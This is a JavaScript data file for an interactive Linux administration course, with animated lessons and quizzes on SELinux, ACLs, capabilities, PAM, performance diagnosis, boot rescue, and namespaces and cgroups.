// ===== ADVANCED =====
window.GUIDE.conceptCats.perf="Performance";
into("access",
anim("chmod 777, and still denied","SELinux and its labels",`
box w 0,1,2.8 nginx | httpd_t | b
box u 4.4,0.2,2.8 1 rwx | | x
box s 4.4,1.8,2.8 2 SELinux | | x
box f 9,1,2.9 index.html | user_home_t | r
note n 0,3.4,11.9 A file moved from a home folder to /srv/www | | x
# The normal rights are fine | Everyone may read it. Even so: 403 Forbidden.
$ ls -l /srv/www/index.html
~ -rw-r--r--. 1 ana ana 512 index.html
w>u | b
u: yes | t
n: | g | | The dot after the rights means: there's a SELinux label
# A second question | SELinux doesn't ask <b>who</b> you are, but <b>what</b>. Every program and every file has a label.
$ ls -Z /srv/www/index.html
~ unconfined_u:object_r:user_home_t:s0 index.html
u>s | t
s: may httpd_t read user_home_t? | v
s/f no
s: no | r
# Why this label? | With <b>mv</b>, a file keeps its old label. With cp, it gets the label of the new folder.
!f
n: | r | | mv brought "home" along
# What did SELinux say? | Every refusal is in the log.
$ sudo ausearch -m avc -ts recent
~ avc: denied { read } comm="nginx" name="index.html" scontext=…httpd_t tcontext=…user_home_t
!s
# The right label | First say what belongs there, then apply it. So it also stays right the next time.
$ sudo semanage fcontext -a -t httpd_sys_content_t '/srv/www(/.*)?'
$ sudo restorecon -Rv /srv/www
f: httpd_sys_content_t | t
w>u | t
u>s | t
s: yes | t
s>f | t
n: | t | | Never setenforce 0 for ever. Then the whole protection is gone
# What's it for? | If nginx is hacked, the attacker is still httpd_t. They can't get at home folders, SSH keys or the database. Not even as root.
w: hacked, httpd_t | r
f: user_home_t | g | | /home/ana
s: may httpd_t read user_home_t? no | v
s/f no
n: | t | | Ubuntu does the same with AppArmor: rules by path instead of label
`),
anim("One more person, please","ACLs and the mask",`
box f 0,0.2,3.4 plan.txt | ana finance rw-r----- | b
box a 5,0.2,3 user::rw- | owner | x
box b 5,1.3,3 group::r-- | finance | x
box m 8.9,1.3,3 mask::r-- | the ceiling | v
box c 5,2.4,3 other::--- | | x
box? u 5,3.5,3 user:carla:rw- | | g
note n 0,4.8,11.9 Carla from sales should be able to read and write. Nobody else | | x
# Three groups aren't enough | Carla isn't the owner and not in finance. Putting her in the group? Then she'd see everything from finance.
!f a b c
# An extra line | An ACL is a list of additional names.
$ setfacl -m u:carla:rw plan.txt
+u
u: carla: rw- | t
m: the ceiling | t | | mask::rw-
n: | t | | Exactly one more person
# You can see it by the + | ls only shows that there's more. getfacl shows the whole list.
$ ls -l plan.txt
~ -rw-rw----+ 1 ana finance 900 plan.txt
$ getfacl plan.txt
~ user::rw-   user:carla:rw-   group::r--   mask::rw-   other::---
n: | g | | Careful: with an ACL, the middle three are the MASK, not the group
# The trap | Somebody runs chmod 640, as always. That now changes the <b>mask</b>.
$ chmod 640 plan.txt
m: the ceiling | r | | mask::r--
u: carla: rw-, effective r-- | r
n: | r | | Carla suddenly can't write any more, although she's still listed
# The mask is the ceiling | For everyone except owner and others: what's in their line <b>and</b> in the mask.
$ setfacl -m m::rw plan.txt
m: the ceiling | t | | mask::rw-
u: carla: rw- | t
# For new files too | A default ACL on the folder is inherited.
$ setfacl -d -m u:carla:rw /srv/plans
n: | t | | Copying? cp -a and rsync -A take ACLs along. Plain cp doesn't
`),
anim("A little bit of root","Capabilities",`
box r 0,0.2,4 root | may do everything | r
box a 5,0.2,3.2 NET_BIND_SERVICE | ports below 1024 | x
box b 8.7,0.2,3.2 NET_ADMIN | change the network | x
box c 5,1.4,3.2 DAC_OVERRIDE | ignore file rights | x
box d 8.7,1.4,3.2 SYS_ADMIN | nearly everything | r
box s 0,2.8,4 shop | user shop | b
box p 5,2.8,3.2 Port 443 | | x
note n 0,4.2,11.9 root isn't one right, but about forty | | x
# A normal user can't have port 443 | Ports below 1024 are reserved.
$ ./shop --port 443
~ listen tcp :443: bind: permission denied
s/p
# As root? | It works. But if the shop is hacked, the attacker has <b>all forty</b>.
s: as root | r
s>p | r
r>a | r
&r>c | r
!b d
n: | r | | A whole bunch of keys for one door
# Only one key | The kernel checks single rights. Give the program just the one it needs.
s: user shop | t
a: yes | t
b: no | x
c: no | x
d: no | x
$ sudo setcap cap_net_bind_service=+ep /opt/shop/shop
s>p | t
p: open | t
n: | t | | Hacked? They could open ports, and nothing more
# It hangs on the file | After an update, the file is a new one, and the right is gone.
p: permission denied | r
n: | r | | "Since the update, it doesn't start any more"
# Better in the service | There, systemd gives it on every start.
$ systemctl cat shop | grep -A1 User
~ User=shop
~ AmbientCapabilities=CAP_NET_BIND_SERVICE
p: open | t
n: | t | | Survives every update
`),
anim("What happens at login","PAM, and locked out after three times",`
box u 0,1.2,2.4 ana | password … | b
box s 3.4,1.2,2.4 login, sudo | know nothing | a
box a 7,0,4.9 auth | Who are you? | x
box c 7,1.1,4.9 account | May you come in now? | x
box p 7,2.2,4.9 password | Change password | x
box e 7,3.3,4.9 session | Prepare everything | x
note n 0,4.6,11.9 PAM: a row of small modules, one after the other | | x
# The program asks PAM | sudo doesn't check any password itself. Which modules are asked is in /etc/pam.d/sudo.
u>s | b
s>a | a
a: pam_unix: compares with /etc/shadow | t
# Right password, but … | The account may have expired, or be allowed only during office hours.
s>c | a
c: pam_unix: still valid | t
# Prepare the session | Set limits, make the home folder, tell systemd.
s>e | a
e: pam_limits, pam_systemd | t
s: logged in | t
n: | t | | Same building blocks for login, sudo, su and the screen lock
# Somebody guesses | pam_faillock counts. After three mistakes (the default), it's closed for 10 minutes.
u: wrong, wrong, wrong | r
u>s*3 | r
s>a | r
a: pam_faillock: 3 of 3, locked | r
s: no | r
# And now you, with the right password | Still no. The message doesn't tell you why.
$ sudo faillock --user ana
~ 2026-12-18 10:41:07 RHOST 10.0.5.99  V
$ sudo faillock --user ana --reset
a: pam_faillock: 0 of 3 | t
s: logged in | t
u: password … | b
n: | t | | The log shows where the attempts came from
# Before you change anything | A mistake in /etc/pam.d locks everybody out, <b>including you</b>. Keep a root window open and test in a second one.
!a c p e
n: | r | | Second window first. Always
`));

mod("access","perf",{id:"perf",title:"Performance: finding the bottleneck",short:"Performance",blurb:"Processor, memory, disk or network? Finding out in one minute.",
lede:"\"The server is slow\" isn't a diagnosis. There are only <b>four places</b> where something can be stuck: processor, memory, disk and network. For each one, you ask the same three questions: how busy, is there a queue, are there errors? That's the <b>USE method</b>, and it takes a minute.",
tags:["USE","load","iowait","PSI","available","steal"],
analogy:{icon:"🛒",t:"The supermarket",p:"The line at the till isn't moving. Are there too few tills (processor)? Is the conveyor belt full (memory)? Is somebody fetching a price from the storeroom (disk)? Or is the card machine waiting for the bank (network)? Hiring a faster cashier helps in only one of these cases."},
remember:["Load average counts those waiting for the processor and those waiting for the disk.","In free -h, look at available, not at free.","Measure first, then change one thing, then measure again."],
traps:["100 % util on an NVMe disk doesn't mean it's full: it can do many things at once.","An average hides everything. 40 ms on average can mean: 99 customers fast, one waits 4 seconds."],
qc:[{q:"Load 40, processor at 5 %. Where do you look first?",o:["Processor","Disk (processes in state D)","Number of users","Clock"],a:1,e:"Those waiting for the disk count towards the load."},{q:"free shows 200 MB free and 9 GB available. Is memory short?",o:["Yes","No: the cache is given back when needed","Only with swap","Can't be said"],a:1,e:"Linux uses free memory as a file cache."}]},`
Bottleneck: The one place that everything else is waiting for.
Utilisation: How busy something is, in percent of the time.
Saturation: How much is waiting because there's no capacity left.
Latency: How long one single action takes.
iowait: Time in which the processor has nothing to do because everybody is waiting for the disk.
Steal: Time in which your virtual machine wanted to calculate but the host gave the processor to others.
PSI: Pressure figures from the kernel: what share of the time work was stuck.`,
{h:"Watch it happen"},
anim("One minute, four questions","The USE method",`
box q 0,0.2,11.9 "The server is slow!" | 8 cores, 16 GB | x
box c 0,1.6,2.7 Processor | ? | x
box m 3.1,1.6,2.7 Memory | ? | x
box d 6.2,1.6,2.7 Disk | ? | x
box n 9.2,1.6,2.7 Network | ? | x
box r 0,3,11.9 Finding | – | x
# How long has this been going on? | Three numbers: the last 1, 5 and 15 minutes.
$ uptime
~ load average: 21.40, 12.10, 4.30
q: load 21 on 8 cores, and rising | r
# Processor: is it busy? | us = your programs, sy = the kernel, id = idle, wa = waiting for the disk.
$ vmstat 1 3
~  r  b   swpd   free   buff  cache   si   so    bi    bo   us sy id wa st
~  1 19      0 412000  81000 9120000   0    0 48200   120    6  2 11 81  0
c: 8% busy, not the cause | t
n: . | x
r: 19 in column b: blocked | g
# Memory: is it running out? | si and so are 0: nothing is being moved to swap. And 9 GB can be freed.
$ free -h
~        total   used   free  shared  buff/cache  available
~ Mem:    15Gi  5.6Gi  402Mi   120Mi       9.0Gi      9.4Gi
m: 9.4 GB available | t
# Disk: there it is | 100% busy, and each request waits 41 ms. A good SSD needs under 1.
$ iostat -xz 1
~ Device   r/s   rkB/s  r_await  aqu-sz  %util
~ nvme1n1  2980  47680    41.20  122.80  100.0
d: 2,980 per second, 41 ms | r
r: gp3 disk at its limit of 3,000 | r
# Who's doing it? | One program reads like mad.
$ pidstat -d 1
~   PID   kB_rd/s   kB_wr/s  Command
~  2101  47210.00    110.00  postgres
d: postgres reads 47 MB/s | r
r: a query without an index | r
# Network, for completeness | No errors, no repeats. Done: one minute, and you know where to look.
$ nstat -az TcpRetransSegs
n: nothing unusual | t
r: create the index, don't buy a server | t
`),
anim("Load 40 and nothing to do","Processor or disk?",`
box a 0,0.2,5.6 Server A | load 40 | r
box b 6.3,0.2,5.6 Server B | load 40 | r
box a1 0,1.5,5.6 Processor | 100% | r | 100
box b1 6.3,1.5,5.6 Processor | 5% | x | 5
box a2 0,2.7,5.6 40 in state R | want to calculate | r
box b2 6.3,2.7,5.6 40 in state D | wait for the disk | g
note n 0,4.1,11.9 The same number, two completely different faults | | x
# Who is counted? | On Linux: those who are <b>running or want to</b> (R), and those who are <b>stuck in the kernel</b> (D).
!a b
# One look is enough | Count the states.
$ ps -eo state | sort | uniq -c | sort -rn
~  212 S
~   40 D
~    2 R
!a2 b2
n: | g | | S is sleeping and doesn't count
# Server A: too much work | Here more cores help, or a program that calculates less.
!a1 a2
$ top -o %CPU
a: add cores, or find the program | t
# Server B: more cores help nothing | They'd all wait too. What are they waiting for?
$ ps -eo pid,state,wchan:25,cmd | awk '$2=="D"' | head -2
~ 4410 D rpc_wait_bit_killable     cp /mnt/nfs/…
b2: waiting for a network drive | r
b: repair the network drive | t
# The modern question | PSI says it directly: in what share of the last 10 seconds was somebody stuck?
$ cat /proc/pressure/io
~ some avg10=87.20 avg60=80.11 avg300=41.02 total=918273645
~ full avg10=84.90 avg60=77.30 avg300=39.10 total=880011223
n: | t | | some = at least one waited. full = nobody could work. Also for cpu and memory
`),
anim("\"Only 200 MB free!\"","What free really says",`
box t 0,0.2,11.9 16 GB memory | | x
box a 0,1.4,5 Programs | 6 GB | b
box c 5.2,1.4,5.6 File cache | 9.8 GB | t
box f 11,1.4,0.9 | 0.2 | x
disk d 9,3,2.9 Disk | | g
box s 4.4,3,2.6 Swap | 0 | x
note n 0,4.4,11.9 Is the memory full? | | x
# Looks full | Yesterday after the restart, 10 GB were free. Today only 0.2. A memory leak?
$ free -h
~        total   used   free  shared  buff/cache  available
~ Mem:    16Gi  6.0Gi  0.2Gi   0.1Gi       9.8Gi      9.7Gi
!f
# No: a full shelf | Every file that's read stays there, in case somebody needs it again. Empty memory would be wasted memory.
d>c | g
n: | t | | Second read: 100 times faster
# Somebody needs more | A program wants 4 GB. The kernel simply throws out old copies. They're still on the disk.
a: 10 GB | b
c: 5.8 GB | t
n: | t | | It costs nothing. That's why available counts: free + what can be given back
# Now it's really tight | If available goes towards 0, the kernel moves pages to the disk, and fetches them back again and again.
a: 15.8 GB | r
c: 0.1 GB | r
s: 2 GB | r
s>d | r
d>s | r
n: | r | | 100 ns in memory become 100,000 ns on the disk
# You can see it here | si and so in vmstat permanently over 0: it's moving back and forth.
$ vmstat 1
~  r  b   swpd   free   si    so   us sy id wa
~  2  8 2097152  98000  18200 17400  4  9  3 84
!s
# And then? | When nothing helps any more, the OOM killer ends a program. You'll see that in the kernel part.
n: | r | | Set an alarm on available, not on free
`),
anim("How fast can a disk be?","IOPS, throughput and the queue",`
box p 0,1,2.6 Program | one after another | b
box q 4,1,3 Queue | 1 | g
disk d 8.8,1,3.1 Disk | 0.5 ms each | v
box r 0,2.6,11.9 Result | – | x | 0
note n 0,4,11.9 How many requests per second can it manage? | | x
# One at a time | The program waits for each answer. 0.5 ms each makes 2,000 per second.
p>q | b
q>d | g
d>p | v
r: 2,000 per second | b | 17
n: | g | | 1 ÷ 0.0005 s = 2,000. A faster processor changes nothing
# Many at once | An SSD has many chips that work side by side. With 4 in the queue, it's four times as many.
p: 4 at once | b
q: 4 | g
p>q*4 | b
q>d*4 | g
r: 8,000 per second, still 0.5 ms each | t | 67
n: | t | | IOPS = in the queue ÷ time for each
# More and more | At some point all chips are busy. From then on, only the <b>queue</b> grows, and everybody waits.
p: 64 at once | r
q: 64 | r
d: 5.3 ms each | r
r: 12,000 per second, but 10 times slower | r | 100
n: | r | | The limit is reached: no gain, only waiting
# In the cloud, the limit is bought | A gp3 disk: 3,000 IOPS and 125 MB/s are included. Whichever is reached first slows you down.
d: gp3: 3,000 and 125 MB/s | v
r: big pieces: 125 MB/s. Small ones: 3,000 × 4 KB = 12 MB/s | g | 50
# So what's 100% util? | Only: "there was always at least one request under way". For an SSD, that's not the limit. Look at <b>await</b> and the queue.
$ iostat -xz 1
~ Device   r/s  r_await  aqu-sz  %util
~ nvme0n1 2000     0.50    1.00  100.0
!q
n: | t | | Waiting time rises = full. util alone says little
`),
table(["Question","Processor","Memory","Disk","Network"],["How busy?","<code>mpstat -P ALL 1</code>","<code>free -h</code> (available)","<code>iostat -xz 1</code> (r/s, w/s)","<code>sar -n DEV 1</code>"],["Who's waiting?","<code>vmstat 1</code> (r &gt; cores)","<code>vmstat 1</code> (si, so)","<code>iostat</code> (aqu-sz, await)","<code>ss -tmi</code>"],["Errors?","<code>dmesg</code>","<code>dmesg | grep -i oom</code>","<code>dmesg</code>, SMART values","<code>ip -s link</code>, <code>nstat</code>"],["Pressure (PSI)","<code>/proc/pressure/cpu</code>","<code>/proc/pressure/memory</code>","<code>/proc/pressure/io</code>","–"],["Who is it?","<code>pidstat 1</code>","<code>ps aux --sort=-rss</code>","<code>pidstat -d 1</code>","<code>ss -tnp</code>"]),
cards(["Steal in the cloud","gold","Column st in vmstat and top","Over a few percent for a long time: the host is overbooked, or your T instance has used up its credits","The cure: another instance type"],["Before you change anything","teal","Write down a number: 95% of requests under … ms","Change one thing only","Measure under the same load"],["Typical culprits","red","A query without an index","Too little memory for the cache","Logging in debug mode","A backup in the middle of the day"])
);
ask("proc","vmstat shows r = 24 on an 8-core server, wa = 0 and us = 98. What's going on?",["The disk is too slow","The processor is the bottleneck: 24 want to calculate, 8 can","Memory is short","Everything's fine"],1,"r counts those running or ready to run. Much more than the number of cores means a queue.");
ask("net","iostat shows %util 100, but r_await 0.2 ms and aqu-sz 1 on an NVMe disk. What does it mean?",["The disk is overloaded","It was always busy with something, but answers quickly: not at its limit","The disk is broken","The file system is full"],1,"%util only says that at least one request was always under way. SSDs can handle many in parallel.");

mod("perf","core",{id:"rescue",title:"Rescue: the server doesn't start",short:"Rescue",blurb:"fstab errors, a broken kernel, lost keys and how to get back in.",
lede:"Sooner or later it happens to everybody: after a restart, the server doesn't come back. The good news: the data is nearly always still there. You need a calm head and <b>one idea</b>: how far did the start get? Each stage has its own tool.",
tags:["emergency mode","GRUB","chroot","fsck","serial console"],
analogy:{icon:"🔑",t:"Locked out",p:"The key breaks off in the front door. You don't tear down the house. You look for another way in: the back door (rescue mode), a window (another kernel), or you carry the safe to the neighbour's and open it there (mount the disk on another machine)."},
remember:["First find out: how far did the start get?","Change only one thing, and write it down.","The disk can always be read on another machine, unless it's encrypted and the key is gone."],
traps:["fsck on a mounted file system destroys data.","In the cloud, there's no keyboard. Set up the serial console or SSM before you need it."],
qc:[{q:"After a restart: \"You are in emergency mode\". What's the most frequent cause?",o:["A broken processor","A wrong line in /etc/fstab","Too many users","DNS"],a:1,e:"A disk that's entered but missing stops the start, unless it has nofail."},{q:"The new kernel doesn't start. What's the quickest way back?",o:["Reinstall","Choose the older kernel in the GRUB menu","Change the disk","Wait"],a:1,e:"The old kernel stays installed for exactly this reason."}]},`
Emergency mode: systemd stops the start and gives you a root shell, because something important is missing.
Rescue system: A small Linux from a USB stick or another disk, to repair the real one.
fsck: Checks and repairs a file system that isn't mounted.
Read-only remount: The kernel allows only reading after disk errors, to prevent worse.
Serial console: A text connection to the machine that works without a network.
Snapshot: A frozen state of a disk that you can go back to.`,
{h:"Watch it happen"},
anim("How far did it get?","One picture on the screen, one diagnosis",`
box a 0,0.2,2.1 UEFI | | x
box b 2.45,0.2,2.1 GRUB | | x
box c 4.9,0.2,2.1 Kernel | | x
box d 7.35,0.2,2.1 initramfs | | x
box e 9.8,0.2,2.1 systemd | | x
box s 0,1.8,11.9 On the screen | – | x
box m 0,3,11.9 What to do | – | x
note n 0,4.4,11.9 The server doesn't come back. Open the console | | x
# Stuck right at the front | The board doesn't find anything it could start from.
a: stuck | r
s: No bootable device | r
m: Right disk? Boot order? Is the disk broken? | g
# GRUB doesn't find its things | It starts, but its files are missing.
a: . | t
b: stuck | r
s: grub rescue> | r
m: Start a rescue system, then reinstall GRUB | g
# The kernel crashes | Often after an update.
b: . | t
c: stuck | r
s: Kernel panic – not syncing | r
m: Choose the older kernel in the menu | g
# The suitcase is missing something | It doesn't find the real disk: wrong UUID, or the driver is missing.
c: . | t
d: stuck | r
s: ALERT! UUID=… does not exist. Dropping to a shell! | r
m: Check the UUID, rebuild the initramfs (update-initramfs -u, dracut -f) | g
# systemd can't go on | Usually a line in fstab.
d: . | t
e: stuck | r
s: You are in emergency mode | r
m: journalctl -xb shows what's missing | g
# Everything's running, but you can't get in | Then it isn't the start, but network, firewall or SSH.
e: . | t
s: web-1 login: | t
m: Log in through the console, then ip a, ss -tlnp, journalctl -u ssh | t
n: | t | | The further it got, the easier the repair
`),
anim("One wrong line in fstab","Emergency mode",`
box s 0,1.2,2.6 systemd | | v
box f 4.4,0.2,3.2 /etc/fstab | UUID=5c1f… /data | x
disk d 9,0.2,2.9 Disk 5c1f | removed yesterday | x
box m 4.4,2.2,3.2 All the others | / /boot network | x
box t 9,2.2,2.9 Waited | 0 s | x | 0
note n 0,3.8,11.9 Yesterday somebody removed the data disk. Today: restart | | x
# systemd reads the list | Everything in fstab is <b>required</b> unless you say otherwise.
s>f | v
f: /data is required | g
# It waits for the disk | 90 seconds, in case it's only slow.
f/d
t: 90 s | r | 100
d: not there | r
# Then it stops | Better not to start than to start halfway, it thinks. So the network never comes up, and you can't get in with SSH.
s: emergency mode | r
m: not started | r
~ You are in emergency mode. After logging in, type "journalctl -xb" …
n: | r | | One missing data disk, and the whole server is gone
# The repair | Log in on the console. If / is read-only, make it writable first.
$ mount -o remount,rw /
$ vi /etc/fstab        # put a # in front of the line, or add nofail
$ systemctl daemon-reload && systemctl default
f: /data with nofail | t
s>m | t
m: running | t
s: . | t
# How it should have been | With nofail, the start goes on. The disk is missing, but you get in and can look.
$ grep data /etc/fstab
~ UUID=5c1f… /data ext4 defaults,nofail,x-systemd.device-timeout=10 0 2
t: 10 s | t | 11
n: | t | | Rule: every disk except / gets nofail. Check with findmnt --verify
`),
anim("The key is gone","Getting into a cloud server without access",`
zone a 0,0.2,5.4,3.2 Broken server | | r
zone b 6.4,0.2,5.5,3.2 Helper | | t
box s 0.4,0.9,2.2 SSH | no key fits | r
box i 2.9,0.9,2.2 web-1 | i-0aaa | x
disk d 1.6,2.1,2.4 Its disk | 20 GB | b
box h 6.8,0.9,2.2 rescue-1 | same zone | t
box m 9.3,0.9,2.2 /mnt | empty | x
note n 0,3.8,11.9 The laptop with the only key was stolen | | x
# Is there an easier way? | With Session Manager or the serial console, you get in without SSH. Try that first.
$ aws ssm start-session --target i-0aaa
~ TargetNotConnected: i-0aaa is not connected.
s: no key, no SSM | r
# First a snapshot | Whatever happens now: you can go back.
$ aws ec2 create-snapshot --volume-id vol-0d… --description "before rescue"
!d
n: | t | | Always the first step
# Take out the disk | Stop the server, not terminate it! Then attach its disk to a healthy one in the same zone.
i: stopped | x
d @8.1,2.1
...
h>d | t
n: | g | | Like putting the hard drive into a friend's computer
# Open it there | It's an ordinary folder now.
$ sudo mount /dev/nvme1n1p1 /mnt
m: the disk of web-1 | t
$ echo "ssh-ed25519 AAAA… ana@new-laptop" | sudo tee -a /mnt/home/ubuntu/.ssh/authorized_keys
n: | t | | xfs complains about a double UUID? mount -o nouuid
# And back again | Unmount, detach, and attach it to the old server under its <b>old name</b>, then start.
$ sudo umount /mnt
m: empty | x
d @1.6,2.1
...
i: running | t
s: new key fits | t
n: | t | | The same trick helps with a broken fstab or firewall
# And for next time | Give every server a role for Session Manager. Then you don't need any keys.
!i
`),
anim("Into the sick system","chroot from a rescue system",`
box r 0,0.3,3 Rescue system | from the USB stick | t
zone z 4.4,0.2,7.5,3.3 The sick system on /mnt | | r
disk d 4.8,0.9,3 Root disk | GRUB broken | r
box k 8.4,0.9,3.1 /dev /proc /sys | missing | x
box c 4.8,2.2,3 Your shell | | x
box g 8.4,2.2,3.1 grub-install | | x
note n 0,3.9,11.9 A program of the sick system should repair the sick system | | x
# Start from something else | A healthy Linux runs from the stick. The sick disk is only an ordinary disk.
$ mount /dev/nvme0n1p2 /mnt && mount /dev/nvme0n1p1 /mnt/boot/efi
r>d | t
# Lend it the windows to the kernel | /dev, /proc and /sys don't lie on the disk. The running kernel makes them, so you pass them on.
$ for d in dev proc sys run; do mount --rbind /$d /mnt/$d; done
k: lent | t
# Step inside | From now on, / is the sick disk. You use <b>its</b> programs and <b>its</b> settings.
$ chroot /mnt /bin/bash
c: / = the sick disk | a
n: | a | | Like stepping into the house through the window
# Repair | Rebuild the suitcase and reinstall the start program.
$ update-initramfs -u -k all
$ grub-install && update-grub
c>g | a
g: done | t
d: GRUB new | t
# Out, and restart | exit, unmount, take out the stick.
$ exit
$ umount -R /mnt && reboot
c: . | x
k: . | x
n: | t | | This also works for a forgotten root password: chroot, then passwd
`),
code("First aid, in this order","bash",`# 1. What does the last start say? (also from a chroot)
journalctl -b -1 -p err
journalctl --list-boots

# 2. Which services failed, and who took so long?
systemctl --failed
systemd-analyze critical-chain

# 3. Is the file system read-only, because of disk errors?
findmnt -no OPTIONS /
dmesg -T | grep -iE 'i/o error|remount|ext4-fs error'

# 4. Check, only UNMOUNTED (xfs: xfs_repair)
umount /data && fsck.ext4 -f /dev/nvme1n1

# 5. In the GRUB menu: press e, and at the end of the line starting with linux add
#    systemd.unit=rescue.target      a small system with a root shell
#    systemd.unit=emergency.target   even smaller, / read-only`),
cards(["Prepare now","teal","Test snapshots: really restore one","Session Manager or serial console","Keep two kernels","A second admin with a key of their own"],["Never do this","red","fsck on a mounted disk","Reinstall before there's a snapshot","Several changes at once"],["Often it's better to replace","blue","With servers that are built automatically: throw away, build anew","Then look for the reason at leisure, using the old disk"])
);
ask("arch","A cloud server doesn't come back after a restart. SSH doesn't work. What do you do first?",["Terminate it and start anew","Look at the console output or the serial console: how far did the start get?","Change the security group","Make the instance bigger"],1,"The last lines on the console tell you which stage is stuck.");
ask("fs","Why do you mount /dev, /proc and /sys into the folder before chroot?",["For speed","They come from the running kernel, not from the disk, and tools like grub-install need them","Otherwise the disk is deleted","For the rights"],1,"Without them, the tools see no devices.");

mod("rescue","trace",{id:"isolate",title:"Isolation: namespaces and cgroups",short:"Isolation",blurb:"What containers are made of, and why a program gets slowed down.",
lede:"For Linux, there's no such thing as a container. There are only <b>normal processes</b> for which the kernel does two things: <b>namespaces</b> limit what they <b>see</b>, and <b>cgroups</b> limit what they <b>use</b>. You can build both by hand, in five commands.",
tags:["namespace","unshare","cgroup v2","memory.max","cpu.max"],
analogy:{icon:"🏨",t:"The hotel room",p:"In your room, you see only your room: your own bathroom, your own door number (namespace). And the minibar is empty when it's empty, no matter how much is in the hotel's cellar (cgroup). But everyone is in the <b>same building</b>: if it burns, it burns for all. That's the shared kernel."},
remember:["Namespaces: what do I see? Cgroups: how much do I get?","A container is a process on the host. You can see it there with ps.","Throttled processor: slow, but alive. No memory: dead."],
traps:["Root in a container without a user namespace is root for the kernel too.","nproc and free often show the whole machine in a container, not the limit."],
qc:[{q:"Which namespace makes a process see itself as PID 1?",o:["net","pid","mnt","uts"],a:1,e:"The pid namespace has its own numbering."},{q:"cpu.max contains \"20000 100000\". How much processor is that?",o:["20 cores","0.2 cores: 20 ms in every 100 ms","2 cores","No limit"],a:1,e:"The first number is the budget, the second the period, both in microseconds."}]},`
Namespace types: pid, net, mnt, uts, ipc, user, cgroup and time: one for each kind of thing a process can see.
unshare: Starts a program in new namespaces.
nsenter: Steps into the namespaces of a running process.
cgroup: A group of processes with a common limit and a common count.
Throttling: The kernel makes a group wait because its processor time for this period is used up.
Overlay file system: Several read-only layers with a writable one on top, shown as one folder.`,
{h:"Watch it happen"},
anim("A container in five commands","What the process sees",`
box h 0,0.2,4.4 The server sees | ps: 212 processes | b
zone z 5.4,0.1,6.5,4.1 What the process sees | | x
box p 5.8,0.8,2.6 Processes | 212 | x
box n 8.9,0.8,2.6 Network | eth0, 10.0.5.40 | x
box f 5.8,2,2.6 Files | / of the server | x
box u 8.9,2,2.6 Name | web-1 | x
box c 5.8,3.1,2.6 bash | PID 4711 | t
box k 0,1.8,4.4 Kernel | one for all | v
note m 0,4.6,11.9 A normal process sees everything | | x
# A name of its own | The uts namespace is the simplest one. Changing it inside changes nothing outside.
$ sudo unshare --uts --pid --net --mount --fork bash
$ hostname mini
u: mini | t
n: only lo, off | t
# Its own numbering | With the pid namespace, it's number 1 inside. Outside, it's still 4711. So that ps knows it, /proc has to be mounted anew.
$ mount -t proc proc /proc && ps aux
~ root  1  bash
~ root  9  ps aux
c: PID 1 | t
p: 2 | t
m: | t | | The same process, two numbers
# Its own files | A folder with a small Linux becomes the new root. That's an <b>image</b>, unpacked.
$ chroot /srv/mini /bin/sh        # real containers: pivot_root
f: / of the image | t
# Its own network | Still empty. A virtual cable (veth) leads from here to a switch on the server.
$ ip link add veth0 type veth peer name eth0 netns 4711
n: eth0, 172.17.0.2 | t
# From outside | For the server, it's a process like any other. Kill it, and the container is gone.
$ ps -o pid,cmd -p 4711
~ 4711 bash
h: ps: 213 processes | b
!k
m: | g | | One kernel for all: a hole in it concerns every container
`),
anim("Not a byte more","memory.high and memory.max",`
box s 0,1,3 shop | in its own cgroup | b
box m 4.4,1,7.5 Memory | 60 MB | t | 30
box k 0,2.6,3 Kernel | | v
box h 4.4,2.6,3.5 memory.high | 160 MB: slow down | g
box x 8.4,2.6,3.5 memory.max | 200 MB: end | r
note n 0,4,11.9 The server has 16 GB. This group may have 200 MB | | x
# A folder is a group | cgroups are folders in /sys/fs/cgroup. Writing a number sets the limit. systemd does it for you.
$ systemd-run --unit=shop -p MemoryHigh=160M -p MemoryMax=200M /opt/shop/shop
$ cat /sys/fs/cgroup/system.slice/shop.service/memory.max
~ 209715200
!h x
# It grows | All processes in the group count together, and so does their file cache.
s>m | b
m: 140 MB | t | 70
# Over the first line | From memory.high on, the kernel <b>slows down</b> the program and takes back pages. It becomes slow, but it lives.
m: 165 MB | g | 83
h: braking | r
k>s slower! | g
n: | g | | An early warning: memory.pressure rises
# Over the second line | If nothing can be taken back any more, the <b>OOM killer</b> comes. But only for this group.
m: 200 MB | r | 100
x: reached | r
k>s SIGKILL | r
s: killed | r
$ systemctl status shop
~ Active: failed (Result: oom-kill)
n: | t | | The server and its neighbours didn't notice a thing
# Count afterwards | How often did it hit which line?
$ cat /sys/fs/cgroup/system.slice/shop.service/memory.events
~ high 2210
~ max 37
~ oom_kill 1
!x
n: | t | | In Docker and Kubernetes: exit code 137 = 128 + 9
`),
anim("Slow, although the server is bored","cpu.max and throttling",`
box s 0,0.3,3.2 shop | 4 threads | b
box q 4.4,0.3,3.4 cpu.max | 50000 100000 | v
box c 9,0.3,2.9 Server | 8 cores, 10% busy | t
box a 0,1.8,5.8 0 to 100 ms | – | x | 0
box b 6.1,1.8,5.8 100 to 200 ms | – | x | 0
note n 0,3.2,11.9 50 ms of processor time in every 100 ms: "half a core" | | x
# One thread | It can calculate for 50 ms, then it has to wait for 50.
s: 1 thread | b
s>c | b
a: 50 ms work, 50 ms pause | g | 50
n: | g | | Half as fast: that's what you wanted
# Four threads | They use up the same budget <b>together</b>: 4 × 12.5 ms. After that, everybody stands still.
s: 4 threads | b
s>c*4 | r
a: budget gone after 12.5 ms, 87.5 ms pause | r | 12
q: used up | r
n: | r | | A request that needs 15 ms of calculation per thread now takes over 100 ms
# The next period | The budget is new, and it starts all over again.
b: 12.5 ms work, 87.5 ms pause | r | 12
q: 50000 100000 | v
# You don't see it in top | There the server looks bored. The truth is in the cgroup.
$ cat /sys/fs/cgroup/system.slice/shop.service/cpu.stat
~ nr_periods 12000
~ nr_throttled 9400
~ throttled_usec 812000000
n: | r | | Slowed down in 78% of all periods
# The cure | Fewer threads, or a bigger budget. Many programs count the cores of the <b>server</b> and start too many threads.
$ systemctl set-property shop CPUQuota=200%
q: 200000 100000 | t
a: 50 ms work with 4 threads, 50 ms reserve | t | 50
b: no waiting | t | 50
n: | t | | In Kubernetes, that's exactly what a CPU limit does
`),
